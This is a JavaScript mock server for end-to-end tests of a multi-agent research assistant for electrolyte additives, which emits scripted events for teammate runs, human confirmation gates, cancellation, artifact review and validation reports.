      tenant_id: "t1",
      artifact_id: "art-2",
      artifact_type: "molecule_candidates",
      title: "候选分子（2 个）",
      summary: "已按 HOMO 能级排序",
      payload: {
        candidates: [
          {
            molecule_id: "M-001",
            name: "1,3-丙烷磺酸内酯",
            properties: { homo_ev: -6.8 },
            rank: 1,
            rationale: "成膜性能好",
          },
          {
            molecule_id: "M-002",
            name: "碳酸亚乙烯酯",
            properties: { homo_ev: -7.3 },
            rank: 2,
            rationale: "常用成膜添加剂",
          },
        ],
        criteria: { weights: { homo_ev: -1.0 } },
      },
      refs: ["art-2", "literature-1"],
      revision: 1,
      supersedes_artifact_id: null,
      tool_call_id: "call-1",
    });
    const list = artifacts.get(sessionId) || [];
    if (!list.some((item) => item.id === "art-2")) {
      list.push({
        id: "art-2",
        tenant_id: "t1",
        session_id: sessionId,
        artifact_type: "molecule_candidates",
        title: "候选分子（2 个）",
        summary: "已按 HOMO 能级排序",
        payload: {
          candidates: [
            {
              molecule_id: "M-001",
              name: "1,3-丙烷磺酸内酯",
              properties: { homo_ev: -6.8 },
              rank: 1,
              rationale: "成膜性能好",
            },
            {
              molecule_id: "M-002",
              name: "碳酸亚乙烯酯",
              properties: { homo_ev: -7.3 },
              rank: 2,
              rationale: "常用成膜添加剂",
            },
          ],
          criteria: { weights: { homo_ev: -1.0 } },
        },
        object_key: null,
        status: "pending_review",
        created_at: now(),
        updated_at: null,
      });
      artifacts.set(sessionId, list);
    }
  }
  const text =
    action === "reject"
      ? "已按您的拒绝跳过该查询，未执行批量物性计算。"
      : "批量物性计算已按您的确认完成，候选分子物性已整理。";
  await delay(40);
  emit(sessionId, "message.delta", { run_id: runId, delta: text.slice(0, 12) });
  await delay(60);
  emit(sessionId, "message.delta", { run_id: runId, delta: text.slice(12) });
  await delay(40);
  const resumeSession = sessions.get(sessionId);
  resumeSession.waiting_for = [];
  resumeSession.run_state = "idle";
  resumeSession.active_run_id = null;
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "idle" });
  const completed = emit(sessionId, "message.completed", {
    run_id: runId,
    tenant_id: "t1",
    role: "assistant",
    content: [{ type: "text", text }],
    status: "completed",
  });
  appendAssistantMessage(sessionId, text, completed.id);
  emit(sessionId, "run.completed", { run_id: runId, status: "completed" });
}


function seedTeamBoardTask(sessionId, overrides = {}) {
  return updateBoardTask(sessionId, {
    id: "team-task-1",
    research_task_id: sessionId,
    parent_task_id: null,
    title: "核对成膜添加剂独立证据",
    detail: "对比含硫添加剂与常规成膜剂的稳定性",
    creator_actor_id: "main",
    assignee_actor_id: "teammate:tm1",
    status: "ready",
    dependencies: [],
    result: null,
    blocked_reason: null,
    error: null,
    record_refs: [],
    version: 1,
    created_at: now(),
    updated_at: now(),
    ...overrides,
  });
}

async function runTeamScript(sessionId, runId) {
  const session = sessions.get(sessionId);
  session.run_state = "running";
  session.active_run_id = runId;
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  await delay(30);
  emit(sessionId, "message.delta", { run_id: runId, delta: "已分派独立调查并同步团队看板。" });
  const teammateRunId = "run-mate";
  const mate = upsertTeammate(sessionId, {
    status: "executing", run_id: teammateRunId, task: "核对成膜添加剂独立证据",
  });
  emit(sessionId, "session.status", {
    tenant_id: "t1", run_id: teammateRunId, status: "running",
    actor_kind: "teammate", actor_id: mate.actor_id,
  });
  await delay(60);
  emit(sessionId, "message.delta", { run_id: teammateRunId, delta: "协作者正在核对独立依据…" });
  const createdTask = seedTeamBoardTask(sessionId);
  emit(sessionId, "team.board.updated", {
    task: createdTask, task_id: createdTask.id, tool_call_id: "call-team-1",
    tool_name: "create_team_task", sequence: 1,
  });
  // Keep the in-progress reply visible across Chromium's assertion polling interval.
  await delay(650);
  emit(sessionId, "message.completed", {
    run_id: teammateRunId, tenant_id: "t1", actor_kind: "teammate", actor_id: mate.actor_id,
    content: [{ type: "text", text: "协作者结论：含硫添加剂 A 的成膜稳定性更高。" }],
    status: "completed", raw_record_refs: ["r3"],
  });
  upsertTeammate(sessionId, {
    status: "completed", result: "含硫添加剂 A 的成膜稳定性更高", raw_record_refs: ["r3"],
  });
  const doneTask = updateBoardTask(sessionId, {
    ...createdTask, status: "completed", version: 2, result: "已核对两条独立依据",
    updated_at: now(),
  });
  emit(sessionId, "team.board.updated", {
    task: doneTask, task_id: doneTask.id, tool_call_id: "call-team-2",
    tool_name: "update_team_task", sequence: 2,
  });
  const teamMessage = {
    id: "team-message-1", research_task_id: sessionId, task_id: doneTask.id,
    sender_actor_id: mate.actor_id, recipient_actor_id: "main",
    content: "独立结论已写入共享任务，请关注配方相容性。", causal_id: "call-team-2",
    correlation_id: doneTask.id, record_refs: ["r3"], created_at: now(),
  };
  const board = teamBoards.get(sessionId);
  board.messages.push(teamMessage);
  emit(sessionId, "team.board.updated", {
    message: teamMessage, message_id: teamMessage.id, tool_call_id: teamMessage.id,
    tool_name: "receive_team_message", sequence: 3,
  });
  emit(sessionId, "run.completed", {
    run_id: teammateRunId, status: "completed", actor_kind: "teammate",
    actor_id: mate.actor_id, teammate_id: mate.id, summary: "协作者已完成独立调查",
  });
  await delay(40);
  const note = {
    schema_version: "1", revision_id: "0190f000-0000-7000-8000-0000000000e2",
    tenant_id: "t1", session_id: sessionId, version: 2,
    content: {
      goal: "核对含硫成膜添加剂与配方相容性",
      hotspots: ["协作者独立结论：含硫添加剂 A 更稳定"],
      hypotheses: ["配方相容性可能受添加剂配比影响"],
      unresolved_questions: ["最优添加比例？"],
      retrieval_manual: "SELECT 仅作为笔记，不代表原始事实",
      source_refs: ["r1"],
    },
    content_sha256: "b".repeat(64), previous_sha256: "a".repeat(64),
    author_id: "u1", created_at: now(), provenance: "agent_summary",
  };
  hotNotes.set(sessionId, {
    schema_version: "1", ok: true, session_id: sessionId, version: 2, note,
  });
  emit(sessionId, "memory.hot_note.updated", { version: 2, note, provenance: "agent_summary" });
  await delay(30);
  const index = {
    schema_version: "1", index_id: "idx-1", tenant_id: "t1", session_id: sessionId,
    version: 1, idempotency_key: "idx-key-1", reason: "保存确定性核验与团队独立结论",
    summary: "主助手摘要：核验通过，协作者发现含硫添加剂 A 更稳定", tags: ["validation", "team"],
    record_refs: [{
      record_id: "r1", kind: "domain.validation.completed", sequence: 1,
      sha256: "a".repeat(64), role: "member",
    }],
    content_sha256: "c".repeat(64), user_id: "u1", actor_id: "main",
    actor_kind: "main_assistant", actor_role: "member", created_at: now(),
    provenance: "agent_summary",
  };
  memoryIndexes.set(sessionId, [index]);
  emit(sessionId, "memory.index.created", { version: 1, index, provenance: "agent_summary" });
  rawArchiveRecords.set(sessionId, [
    ...(rawArchiveRecords.get(sessionId) || []),
    rawRecord("r3", sessionId, 3, "collaboration.message", {
      content: "独立结论已写入共享任务，请关注配方相容性。",
    }),
  ]);
  rawArchiveStatuses.set(sessionId, {
    record_count: 3, archive: "complete", prompt_trimmed: false, raw_missing: false,
    last_sequence: 3, anomaly_count: 0, pending_count: 0, limited_count: 0,
    object_incomplete: false, historical_limited: false,
  });
  const text = "团队已返回独立结论，已更新热点笔记与语义索引。";
  emit(sessionId, "message.completed", {
    run_id: runId, tenant_id: "t1", actor_kind: "main_assistant", actor_id: "main",
    content: [{ type: "text", text }], status: "completed",
  });
  appendAssistantMessage(sessionId, text);
  session.run_state = "idle";
  session.active_run_id = null;
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "idle" });
  emit(sessionId, "run.completed", { run_id: runId, status: "completed" });
}

async function runTeamGateScript(sessionId, runId) {
  const session = sessions.get(sessionId);
  session.run_state = "running";
  session.active_run_id = runId;
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  await delay(30);
  const mate = upsertTeammate(sessionId, {
    status: "waiting", run_id: "run-mate-gate", task: "批量检索协作者证据",
  });
  emit(sessionId, "session.status", {
    tenant_id: "t1", run_id: "run-mate-gate", status: "running",
    actor_kind: "teammate", actor_id: mate.actor_id,
  });
  const review = {
    tool_call_id: "call-team-gate", tool_name: "search_compounds", mcp_server: "compound",
    input: { query: "含硫成膜添加剂", top_k: 20 },
    reason: "协作者批量检索需您确认",
  };
  emit(sessionId, "review.decided", {
    tenant_id: "t1", ...review, decision: "escalate", rule: "classifier", review_mode: "auto",
    actor_kind: "teammate", actor_id: mate.actor_id,
  });
  const gate = {
    tenant_id: "t1", run_id: "run-mate-gate", interrupt_id: "gate-team-1",
    actor_kind: "teammate", actor_id: mate.actor_id, version: 2, reviews: [review],
  };
  emit(sessionId, "interrupt.requested", gate);
  storePendingConfirmation(sessionId, gate);
  session.run_state = "interrupted";
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "interrupted" });
}

async function runTeamGateResumeScript(sessionId, interruptId, action) {
  const session = sessions.get(sessionId);
  session.run_state = "running";
  emit(sessionId, "interrupt.resolved", {
    tenant_id: "t1", interrupt_id: interruptId, action,
    decisions: [{
      tenant_id: "t1", tool_call_id: "call-team-gate", tool_name: "search_compounds",
      mcp_server: "compound", input: { query: "含硫成膜添加剂", top_k: 20 },
      decision: action === "reject" ? "deny" : "allow",
      reason: action === "reject" ? "用户拒绝协作者批量检索" : "用户已确认协作者批量检索",
      rule: action === "reject" ? "human_reject" : "human_confirm", review_mode: "auto",
    }],
  });
  await delay(40);
  if (action !== "reject") {
    const mate = upsertTeammate(sessionId, { status: "completed", result: "发现含硫添加剂 A 更稳定" });
    emit(sessionId, "message.completed", {
      run_id: "run-mate-gate", tenant_id: "t1", actor_kind: "teammate", actor_id: mate.actor_id,
      content: [{ type: "text", text: "协作者检索完成：含硫添加剂 A 稳定性更高。" }],
      status: "completed",
    });
    emit(sessionId, "run.completed", {
      run_id: "run-mate-gate", status: "completed", actor_kind: "teammate",
      actor_id: mate.actor_id, summary: "协作者确认后完成检索",
    });
  }
  const text = action === "reject"
    ? "已按您的拒绝停止协作者检索，未执行批量查询。"
    : "协作者批量检索已按您的确认完成，结论已汇总。";
  await delay(40);
  emit(sessionId, "message.completed", {
    run_id: session.active_run_id || "run-team-gate", tenant_id: "t1",
    actor_kind: "main_assistant", actor_id: "main",
    content: [{ type: "text", text }], status: "completed",
  });
  appendAssistantMessage(sessionId, text);
  session.run_state = "idle";
  session.active_run_id = null;
  emit(sessionId, "session.status", {
    tenant_id: "t1", run_id: session.active_run_id || "run-team-gate", status: "idle",
  });
  emit(sessionId, "run.completed", { run_id: session.active_run_id || "run-team-gate", status: "completed" });
}

async function runTeamCancelScript(sessionId, runId) {
  const session = sessions.get(sessionId);
  session.run_state = "running";
  session.active_run_id = runId;
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  await delay(30);
  const mate = upsertTeammate(sessionId, {
    status: "executing", run_id: "run-mate-cancel", task: "耗时调查（可取消）",
  });
  emit(sessionId, "session.status", {
    tenant_id: "t1", run_id: "run-mate-cancel", status: "running",
    actor_kind: "teammate", actor_id: mate.actor_id,
  });
  emit(sessionId, "message.delta", { run_id: "run-mate-cancel", delta: "协作者正在执行长任务…" });
  const task = seedTeamBoardTask(sessionId, {
    title: "可取消的团队调查", status: "executing", version: 1,
  });
  emit(sessionId, "team.board.updated", {
    task, task_id: task.id, tool_call_id: "call-team-cancel", tool_name: "update_team_task", sequence: 1,
  });
  await delay(2500);
  const latest = (teammatesBySession.get(sessionId) || []).find((item) => item.id === mate.id);
  const cancelled = latest?.status === "cancelled";
  if (cancelled) {
    const cancelledTask = updateBoardTask(sessionId, {
      ...task, status: "cancelled", version: 2, blocked_reason: "用户取消协作者", updated_at: now(),
    });
    emit(sessionId, "team.board.updated", {
      task: cancelledTask, task_id: cancelledTask.id, tool_call_id: "call-team-cancel-2",
      tool_name: "update_team_task", sequence: 2,
    });
  }
  const text = cancelled
    ? "已取消协作者，团队任务已停止。"
    : "协作者长任务已完成。";
  if (!cancelled) {
    upsertTeammate(sessionId, { status: "completed", result: "长任务完成" });
    emit(sessionId, "message.completed", {
      run_id: "run-mate-cancel", tenant_id: "t1", actor_kind: "teammate", actor_id: mate.actor_id,
      content: [{ type: "text", text: "协作者长任务已完成。" }], status: "completed",
    });
  }
  await delay(40);
  emit(sessionId, "message.completed", {
    run_id: runId, tenant_id: "t1", actor_kind: "main_assistant", actor_id: "main",
    content: [{ type: "text", text }], status: "completed",
  });
  appendAssistantMessage(sessionId, text);
  session.run_state = "idle";
  session.active_run_id = null;
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "idle" });
  emit(sessionId, "run.completed", { run_id: runId, status: "completed" });
}

function lineageTree() {
  const nodes = new Map();
  for (const session of sessions.values()) {
    nodes.set(session.id, { ...session, children: [] });
  }
  const roots = [];
  for (const node of nodes.values()) {
    if (node.parent_session_id && nodes.has(node.parent_session_id)) {
      nodes.get(node.parent_session_id).children.push(node);
    } else {
      roots.push(node);
    }
  }
  return roots;
}

function findSession(id) {
  return sessions.get(id) || null;
}

function incomingHandoff(sessionId) {
  return (
    handoffs.find((item) => item.to_session_id === sessionId && item.status === "confirmed") ||
    null
  );
}

function handoffContext(sessionId) {
  const handoff = incomingHandoff(sessionId);
  if (!handoff) return { handoff: null, artifacts: [] };
  const sourceArtifacts = artifacts.get(handoff.from_session_id) || [];
  const referenced = handoff.artifact_refs
    .map((ref) => sourceArtifacts.find((item) => item.id === ref))
    .filter(Boolean);
  return { handoff, artifacts: referenced };
}

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, `http://127.0.0.1:${PORT}`);
  const path = url.pathname;
  const method = req.method || "GET";

  if (method === "GET" && path === "/healthz") {
    return sendJson(res, 200, { status: "ok" });
  }
  if (method === "POST" && path === "/__seed-legacy-surfaces") {
    seedContextProjections("s1");
    seedLegacyContextSurfaces("s1");
    return sendJson(res, 200, { seeded: true });
  }
  if (method === "POST" && path === "/__reset") {
    resetState();
    releaseAsync?.();
    asyncBlock = releaseAsync = undefined;
    return sendJson(res, 200, { reset: true });
  }
  if (method === "POST" && path === "/__async/hold") {
    asyncBlock = new Promise((resolve) => { releaseAsync = resolve; });
    return sendJson(res, 200, { waiting: true });
  }
  if (method === "POST" && path === "/__async/complete" && releaseAsync) {
    releaseAsync();
    asyncBlock = releaseAsync = undefined;
    return sendJson(res, 200, { waiting: false });
  }
  if (method === "GET" && path === "/api/auth/me") {
    return sendJson(res, 200, { user: currentUser });
  }
  if (method === "POST" && path === "/api/auth/login") {
    const body = await readBody(req);
    if (!body.username || !body.password) {
      return sendJson(res, 401, { code: "UNAUTHENTICATED", message: "账号或密码错误" });
    }
    const name = String(body.username || "").toLowerCase();
    currentUser = name.includes("viewer") || name.includes("guest")
      ? users.viewer
      : name.includes("admin")
        ? users.admin
        : users.member;
    return sendJson(res, 200, { user: currentUser });
  }
  if (method === "POST" && path === "/api/auth/logout") {
    currentUser = null;
    return sendJson(res, 204, null);
  }
  if (method === "GET" && path === "/api/sessions/lineage") {
    return sendJson(res, 200, { roots: lineageTree() });
  }
  if (method === "GET" && path === "/api/sessions") {
    return sendJson(res, 200, { sessions: [...sessions.values()] });
  }
  if (method === "POST" && path === "/api/sessions") {
    if (!currentUser || currentUser.role === "viewer") return rejectForbidden(res);
    const body = await readBody(req);
    const created = createSessionRecord({
      kind: "research_task",
      stage: null,
      title: body.title || "新会话",
    });
    return sendJson(res, 201, { session: created });
  }

  const sessionMatch = path.match(/^\/api\/sessions\/([^/]+)(?:\/(.*))?$/);
  if (sessionMatch) {
    const sessionId = sessionMatch[1];
    const rest = sessionMatch[2] || "";
    const session = findSession(sessionId);
    if (!session) {
      return sendJson(res, 404, { code: "NOT_FOUND", message: "session not found" });
    }
    const writeMethod = ["POST", "PATCH", "PUT", "DELETE"].includes(method);
    if (writeMethod && !currentUser) {
      return sendJson(res, 401, { code: "UNAUTHENTICATED", message: "login required" });
    }
    if (writeMethod && !canWriteSession(session)) return rejectForbidden(res);
    if (method === "GET" && rest === "") {
      return sendJson(res, 200, { session });
    }
    if (method === "GET" && rest === "teammates") {
      return sendJson(res, 200, { teammates: teammatesBySession.get(sessionId) || [] });
    }
    const cancelTeammateMatch = rest.match(/^teammates\/([^/]+)\/cancel$/);
    if (method === "POST" && cancelTeammateMatch) {
      const list = teammatesBySession.get(sessionId) || [];
      const teammate = list.find((item) => item.id === cancelTeammateMatch[1]);
      if (!teammate) return sendJson(res, 404, { code: "NOT_FOUND", message: "teammate not found" });
      teammate.status = "cancelled";
      teammate.updated_at = now();
      emit(sessionId, "session.status", {
        tenant_id: "t1", run_id: teammate.run_id || "run-teammate", status: "cancelled",
        actor_kind: "teammate", actor_id: teammate.actor_id,
      });
      emit(sessionId, "run.completed", {
        run_id: teammate.run_id || "run-teammate", status: "cancelled",
        actor_kind: "teammate", actor_id: teammate.actor_id, summary: "协作者已按用户请求取消",
      });
      return sendJson(res, 202, { teammate });
    }
    if (method === "GET" && rest === "team-board") {
      return sendJson(res, 200, teamBoards.get(sessionId) || { tasks: [], messages: [] });
    }
    if (method === "POST" && rest === "team-adjustments") {
      const body = await readBody(req);
      const content = String(body.content || "").trim();
      if (!content) return sendJson(res, 400, { code: "INVALID_INPUT", message: "content required" });
      const board = teamBoards.get(sessionId) || { tasks: [], messages: [] };
      if (body.task_id) {
        const task = board.tasks.find((item) => item.id === body.task_id);
        if (!task) return sendJson(res, 403, { code: "FORBIDDEN", message: "task outside scope" });
        if (
          content.includes("触发版本冲突") ||
          (typeof body.expected_task_version === "number" &&
            task.version !== body.expected_task_version)
        ) {
          return sendJson(res, 409, { code: "CONFLICT", message: "task version conflict" });
        }
      }
      return sendJson(res, 202, { accepted: true });
    }
    if (method === "GET" && rest === "confirmations") {
      return sendJson(res, 200, { confirmations: pendingConfirmations.get(sessionId) || [] });
    }
    if (method === "GET" && rest === "memory-indexes") {
      return sendJson(res, 200, { indexes: memoryIndexes.get(sessionId) || [] });
    }
    if (method === "GET" && rest === "raw-records") {
      return sendJson(res, 200, {
        records: rawArchiveRecords.get(sessionId) || [],
        status: rawArchiveStatuses.get(sessionId),
      });
    }
    if (method === "GET" && rest === "raw-records/reconciliation") {
      return sendJson(res, 200, { anomalies: rawArchiveAnomalies.get(sessionId) || [] });
    }
    const rawRecordMatch = rest.match(/^raw-records\/([^/]+)$/);
    if (method === "GET" && rawRecordMatch) {
      const record = (rawArchiveRecords.get(sessionId) || [])
        .find((item) => item.id === rawRecordMatch[1]);
      return record
        ? sendJson(res, 200, { record })
        : sendJson(res, 404, { code: "NOT_FOUND", message: "record not found" });
    }
    if (method === "GET" && rest === "messages") {
      return sendJson(res, 200, { messages: messages.get(sessionId) || [] });
    }
    if (method === "POST" && rest === "messages") {
      if (session.kind === "legacy_stage") {
        return sendJson(res, 409, { code: "CONFLICT", message: "historical stage session is read-only" });
      }
      const body = await readBody(req);
      const text = String(body.content || "");
      const message = appendUserMessage(sessionId, text);
      if (session.run_state === "waiting") {
        // Follow-up input is queued while the existing operation is pending.
        return sendJson(res, 202, { message, run_id: `queued-${message.id}` });
      }
      const runId = `run-${message.id}`;
      sendJson(res, 202, { message, run_id: runId });
      const validationMode = text.includes("不合法配方") ? "invalid" :
        text.includes("修正后重试") ? "correct" : text.includes("重复发布") ? "correct" :
        text.includes("无规则覆盖") ? "uncovered" : text.includes("伪造") ? "forged" :
        text.includes("篡改") ? "tampered" : null;
      if (validationMode) {
        void runValidationScript(sessionId, runId, validationMode);
      } else if (text.includes("产物展示降级")) {
        void runArtifactDisplayScript(sessionId, runId, "degraded");
      } else if (text.includes("产物展示多产物")) {
        void runArtifactDisplayScript(sessionId, runId, "multi");
      } else if (text.includes("产物展示")) {
        void runArtifactDisplayScript(sessionId, runId, "valid");
      } else if (text.includes("上下文展示")) {
        void runContextSurfaceScript(sessionId, runId, "all");
      } else if (text.includes("上下文降级")) {
        void runContextSurfaceScript(sessionId, runId, "degraded");
      } else if (text.includes("上下文错配")) {
        void runContextSurfaceScript(sessionId, runId, "mismatch");
      } else if (text.includes("查询记录展示降级")) {
        void runQueryRecordDisplayScript(sessionId, runId, "degraded");
      } else if (text.includes("查询记录展示")) {
        void runQueryRecordDisplayScript(sessionId, runId, "generated");
      } else if (text.includes("降级界面")) {
        void runInterfaceScript(sessionId, runId, "degraded");
      } else if (text.includes("生成界面")) {
        void runInterfaceScript(sessionId, runId, "valid");
      } else if (text.includes("新路径禁用自由视图")) {
        void runLiveRetiredFreeViewScript(sessionId, runId);
      } else if (text.includes("自由视图缺引用")) {
        void runFreeViewScript(sessionId, runId, "missing-ref");
      } else if (text.includes("自由视图缺记录")) {
        void runFreeViewScript(sessionId, runId, "missing-record");
      } else if (text.includes("自由视图多引用")) {
        void runFreeViewScript(sessionId, runId, "multi-ref");
      } else if (text.includes("自由视图内联数据")) {
        void runFreeViewScript(sessionId, runId, "inline");
      } else if (text.includes("自由视图非法")) {
        void runFreeViewScript(sessionId, runId, "nonpinned");
      } else if (text.includes("自由视图查询参数")) {
        void runFreeViewScript(sessionId, runId, "nonpinned-query");
      } else if (text.includes("自由视图片段")) {
        void runFreeViewScript(sessionId, runId, "nonpinned-fragment");
      } else if (text.includes("自由视图外联")) {
        void runFreeViewScript(sessionId, runId, "egress");
      } else if (text.includes("自由视图自动发送")) {
        void runFreeViewScript(sessionId, runId, "autosend");
      } else if (text.includes("自由视图 3D 缺构象")) {
        void runFreeViewScript(sessionId, runId, "3d-missing-conformer");
      } else if (text.includes("自由视图 3D 缺记录")) {
        void runFreeViewScript(sessionId, runId, "3d-missing-record");
      } else if (text.includes("自由视图 3D 自造坐标")) {
        void runFreeViewScript(sessionId, runId, "3d-inline-atoms");
      } else if (text.includes("自由视图 3D 结构文本几何")) {
        void runFreeViewScript(sessionId, runId, "3d-smiles-geometry");
      } else if (text.includes("自由视图 3D 分子")) {
        void runFreeViewScript(sessionId, runId, "3d");
      } else if (text.includes("受控三维分子视图")) {
        void runMolecule3DScript(sessionId, runId, "valid");
      } else if (text.includes("受控三维缺构象")) {
        void runMolecule3DScript(sessionId, runId, "missing-conformer");
      } else if (text.includes("受控三维构象错误")) {
        void runMolecule3DScript(sessionId, runId, "conformer-error");
      } else if (text.includes("受控三维坐标不一致")) {
        void runMolecule3DScript(sessionId, runId, "mismatch");
      } else if (text.includes("自由视图")) {
        void runFreeViewScript(sessionId, runId, "valid");
      } else if (text.includes("团队确认")) {
        void runTeamGateScript(sessionId, runId);
      } else if (text.includes("团队取消")) {
        void runTeamCancelScript(sessionId, runId);
      } else if (text.includes("团队异步") || text.includes("异步团队")) {
        void runTeamScript(sessionId, runId);
      } else if (text.includes("异步失败")) {
        void runAsyncScript(sessionId, runId, true);
      } else if (text.includes("异步")) {
        void runAsyncScript(sessionId, runId);
      } else if (text.includes("越权")) {
        void runDenyScript(sessionId, runId);
      } else if (text.includes("修订")) {
        void runSimpleReplyScript(sessionId, runId, "已根据新增约束修订同一研发任务的计划。");
      } else if (session.kind === "research_task") {
        void runEscalateScript(sessionId, runId);
      } else {
        void runSimpleReplyScript(sessionId, runId, "已根据交接文档开始配方筛查。");
      }
      return;
    }
    if (method === "GET" && rest === "hot-note") {
      return sendJson(res, 200, hotNote(sessionId));
    }
    if (method === "GET" && rest === "hot-note/history") {
      const current = hotNote(sessionId);
      return sendJson(res, 200, { ...current, versions: current.note ? [current.note] : [], note: undefined });
    }
    if (method === "GET" && rest === "events") {
      res.writeHead(200, {
        "Content-Type": "text/event-stream; charset=utf-8",
        "Cache-Control": "no-cache",
        Connection: "keep-alive",
      });
      res.write(": connected\n\n");
      const after = url.searchParams.get("after");
      if (after && after !== "0-0" && after !== "$") {
        const afterId = Number(after);
        for (const event of events.get(sessionId) || []) {
          if (Number(event.id) > afterId) {
            res.write(`id: ${event.id}\ndata: ${JSON.stringify(event)}\n\n`);
          }
        }
      }
      const clients = sseClients.get(sessionId) || new Set();
      clients.add(res);
      sseClients.set(sessionId, clients);
      req.on("close", () => {
        clients.delete(res);
      });
      return;
    }
    if (method === "GET" && rest === "artifacts") {
      return sendJson(res, 200, { artifacts: artifacts.get(sessionId) || [] });
    }
    const artifactMatch = rest.match(/^artifacts\/([^/]+)$/);
    if (method === "PATCH" && artifactMatch) {
      const body = await readBody(req);
      const list = artifacts.get(sessionId) || [];
      const artifact = list.find((item) => item.id === artifactMatch[1]);
      if (!artifact) {
        return sendJson(res, 404, { code: "NOT_FOUND", message: "artifact not found" });
      }
      if (session.kind === "legacy_stage") {
        return sendJson(res, 409, { code: "CONFLICT", message: "historical stage session is read-only" });
      }
      if (body.action === "edit") {
        const revision = {
          ...artifact,
          id: `${artifact.id}-revision-2`,
          revision: (artifact.revision || 1) + 1,
          supersedes_artifact_id: artifact.id,
          payload: body.payload || artifact.payload,
          status: "pending_review",
          created_at: now(),
          updated_at: now(),
        };
        list.push(revision);
        return sendJson(res, 200, { artifact: revision });
      }
      if (body.action === "confirm") artifact.status = "approved";
      if (body.action === "reject") artifact.status = "rejected";
      artifact.updated_at = now();
      return sendJson(res, 200, { artifact });
    }
    if (method === "GET" && rest === "handoffs") {
      const outgoing = handoffs.filter((item) => item.from_session_id === sessionId);
      return sendJson(res, 200, { handoffs: outgoing, incoming: incomingHandoff(sessionId) });
    }
    if (method === "GET" && rest === "handoff-context") {
      return sendJson(res, 200, handoffContext(sessionId));
    }
    if (method === "POST" && rest === "handoff/drafts") {
      return sendJson(res, 409, { code: "CONFLICT", message: "handoffs are not available" });
    }
    if (method === "POST" && rest.match(/^handoffs\/([^/]+)\/confirm$/)) {
      return sendJson(res, 409, { code: "CONFLICT", message: "handoffs are not available" });
    }
    if (method === "POST" && rest === "handoff/retry") {
      return sendJson(res, 409, { code: "CONFLICT", message: "historical stage session is read-only" });
    }
    if (method === "PATCH" && rest === "review-mode") {
      const body = await readBody(req);
      session.review_mode = body.mode === "manual" ? "manual" : "auto";
      session.updated_at = now();
      return sendJson(res, 200, { session });
    }
    if (method === "POST" && rest === "stop") {
      if (session.run_state === "waiting") {
        session.run_state = "cancelled";
        session.waiting_for = [];
        session.active_run_id = null;
        return sendJson(res, 202, { cancelled: false });
      }
      const stoppedRunId = session.active_run_id || `stop-${Date.now()}`;
      session.run_state = "cancelled";
      session.active_run_id = null;
      emit(sessionId, "session.status", {
        tenant_id: "t1", run_id: stoppedRunId, status: "cancelled",
      });
      emit(sessionId, "run.completed", { run_id: stoppedRunId, status: "cancelled" });
      return sendJson(res, 202, { cancelled: true });
    }
    const resumeMatch = rest.match(/^interrupts\/([^/]+)\/resume$/);
    if (method === "POST" && resumeMatch) {
      const body = await readBody(req);
      const action = ["confirm", "edit", "reject"].includes(body.action) ? body.action : "reject";
      clearPendingConfirmation(sessionId, resumeMatch[1]);
      sendJson(res, 202, { run_id: `run-resume-${resumeMatch[1]}` });
      if (resumeMatch[1].startsWith("int-127-")) {
        void runValidationResumeScript(sessionId, resumeMatch[1], action);
      } else if (resumeMatch[1].startsWith("gate-team")) {
        void runTeamGateResumeScript(sessionId, resumeMatch[1], action);
      } else {
        void runResumeScript(sessionId, resumeMatch[1], action, body.args);
      }
      return;
    }
  }

  return sendJson(res, 404, { code: "NOT_FOUND", message: `no mock route for ${method} ${path}` });
});

server.listen(PORT, "127.0.0.1", () => {
  console.log(`mock control-plane listening on http://127.0.0.1:${PORT}`);
});

// #127 deterministic validation scenario. The mock emits the same public SSE
// contracts as the runtime so the browser exercises correction and replay.
function validationReport(status, operationId, artifactId = null) {
  return {
    validation_id: `validation-${operationId}`,
    artifact_id: artifactId,
    domain: "formulation_candidates",
    status,
    passed: status === "passed" || status === "passed_with_warnings",
    scope: {
      domain: "配方与工艺参数",
      covered: status === "indeterminate" ? [] : ["ratio.sum", "regulatory.forbidden_substance"],
      limitations: ["仅通过当前编码规则，不证明可合成、绝对安全或实验成功"],
    },
    input: { components: BASE_COMPONENTS, name: "127 候选" },
    input_hash: `sha256:${operationId.padEnd(64, "0").slice(0, 64)}`,
    artifact_payload_hash: artifactId ? `sha256:${"b".repeat(64)}` : null,
    rule_set_version: "rules-v127",
    implementation_version: "formulation-rules.evaluator-v1",
    violations: status === "failed" ? [{
      code: "hard_constraint_failed", kind: "violation",
      message: "禁用组分与配比之和违反硬约束", input_ref: "components[0]", details: {},
    }] : [],
    indeterminate: status === "indeterminate" ? [{
      code: "no_applicable_rules", kind: "indeterminate",
      message: "没有已编码规则覆盖", input_ref: "components", details: {},
    }] : [],
    warnings: [], findings: [],
  };
}

function emitPublicationTool(sessionId, runId, operationId, { gate = true, tamper = false } = {}) {
  const base = {
    tenant_id: "t1", tool_call_id: `call-${operationId}`,
    tool_name: "validate_and_publish_formulation", mcp_server: "formulation",
    input: { components: BASE_COMPONENTS, operation_id: operationId },
  };
  if (gate) {
    emit(sessionId, "review.decided", { ...base, decision: "escalate",
      reason: "发布正式候选需独立人工确认", rule: "consequential_publication", review_mode: "auto" });
    emit(sessionId, "interrupt.requested", { tenant_id: "t1", run_id: runId,
      interrupt_id: `int-${operationId}`, reviews: [{ ...base, reason: "发布正式候选需独立人工确认" }] });
    emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "interrupted" });
    return;
  }
  emit(sessionId, "tool_call.started", { ...base, review_result: "escalate" });
  const artifactId = `artifact-${operationId}`;
  emit(sessionId, "tool_call.completed", { ...base, status: "success",
    output: { ok: true, validation: validationReport("passed", operationId, artifactId),
      artifact_card: { artifact_type: "formulation_candidates", title: "127 已核验候选",
        summary: "仅通过当前编码规则", payload: { candidates: [{ name: "127 候选", components: BASE_COMPONENTS }] },
        refs: [artifactId], artifact_id: artifactId, validation_state: "verified",
        validation: validationReport("passed", operationId, artifactId) }, summary: "已发布" },
    error: null, duration_ms: 8, review_result: "escalate" });
  if (!tamper) {
    const payload = { candidates: [{ name: "127 候选", components: BASE_COMPONENTS }] };
    const report = validationReport("passed", operationId, artifactId);
